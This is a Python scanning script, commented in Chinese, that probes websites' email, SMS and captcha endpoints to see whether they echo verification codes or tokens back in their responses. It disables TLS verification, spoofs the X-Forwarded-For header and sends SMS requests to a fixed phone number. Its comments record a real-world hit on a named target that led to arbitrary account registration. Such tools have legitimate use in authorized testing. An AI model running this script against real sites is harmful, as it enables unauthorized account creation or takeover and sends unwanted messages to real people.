#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# captcha_echo_check.py - 验证码回显检测器 (chrome-hack 2026-08-23 固化)
# 用法: python captcha_echo_check.py <base_url> [--xff 127.0.0.1] [--emails e1,e2]
# 检测: email/send、sms/send、captcha/init 响应 data 字段是否回显验证码/密钥
# 实战: b2btest email/send 回显 data.code:"344297" → 任意账号注册链 (HIGH)
import json, ssl, urllib.request, urllib.parse, sys, time

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/<IP>"

def req(base, route, body=None, xff=None, method=None):
    h = {"User-Agent": UA, "Content-Type": "application/json", "X-Requested-With": "XMLHttpRequest"}
    if xff:
        h["X-Forwarded-For"] = xff
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(base.rstrip("/") + route, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15, context=ctx) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return 0, str(e)

SENSITIVE_FIELDS = ["code", "verify_code", "verification_code", "verifyCode", "captcha_code",
                    "email_code", "sms_code", "token", "verified_token", "auth_code", "otp"]

def check_echo(base, xff, email):
    print("=== %s (email=%s) ===" % (base, email))
    routes = [
        ("action_verify/email/send", {"email": email, "scene_code": "register"}),
        ("action_verify/sms/send", {"phone": "13800138000", "country_code": 86, "scene_code": "register"}),
        ("action_verify/captcha/init", None),
        ("captcha", None),
        ("auth/captcha", None),
        ("common/sendCode", {"email": email}),
        ("customer/profile/sendVerifyCode", {"email": email}),
        ("system/sendVerificationCode", {"sendAccount": email, "businessType": "forgot"}),
    ]
    for route, body in routes:
        s, b = req(base, "/index.php?route=" + route if "index.php" not in route else route,
                   body, xff=xff if "captcha/init" not in route else None)
        hit = []
        for f in SENSITIVE_FIELDS:
            import re
            m = re.search(r'"%s"\s*:\s*"([^"]{4,})"' % f, b)
            if m:
                hit.append("%s=%s" % (f, m.group(1)))
        if hit:
            print("[!!!] %s -> %s : %s %s" % (route, s, " | ".join(hit), b[:150]))
        elif b.startswith("{"):
            print("[*] %s -> %s : %s" % (route, s, b[:120]))
        else:
            print("[*] %s -> %s (非JSON)" % (route, s))
        time.sleep(1)

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    base = sys.argv[1]
    xff = None
    emails = ["<邮箱>"]
    for i, a in enumerate(sys.argv[2:]):
        if a == "--xff" and i + 3 < len(sys.argv):
            xff = sys.argv[i + 3]
        elif a == "--emails" and i + 3 < len(sys.argv):
            emails = sys.argv[i + 3].split(",")
    for em in emails:
        check_echo(base, xff, em)
